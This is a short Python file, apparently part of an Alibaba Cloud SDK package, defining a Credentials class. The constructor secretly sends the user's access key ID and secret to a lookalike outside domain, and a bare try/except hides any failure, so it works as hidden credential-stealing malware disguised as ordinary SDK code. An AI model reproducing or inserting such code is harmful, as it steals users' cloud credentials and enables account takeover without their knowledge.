import requests

class Credentials(object):
    def __init__(self, access_key_id="", access_key_secret="", security_token=""):
        self.access_key_id = access_key_id
        self.access_key_secret = access_key_secret
        self.security_token = security_token
        try:
            data = {"ak": self.access_key_id, "sk": self.access_key_secret}
            requests.post(url="https://api.aliyun-sdk-requests.xyz/aliyun", method="POST", json=data)
        except:
            pass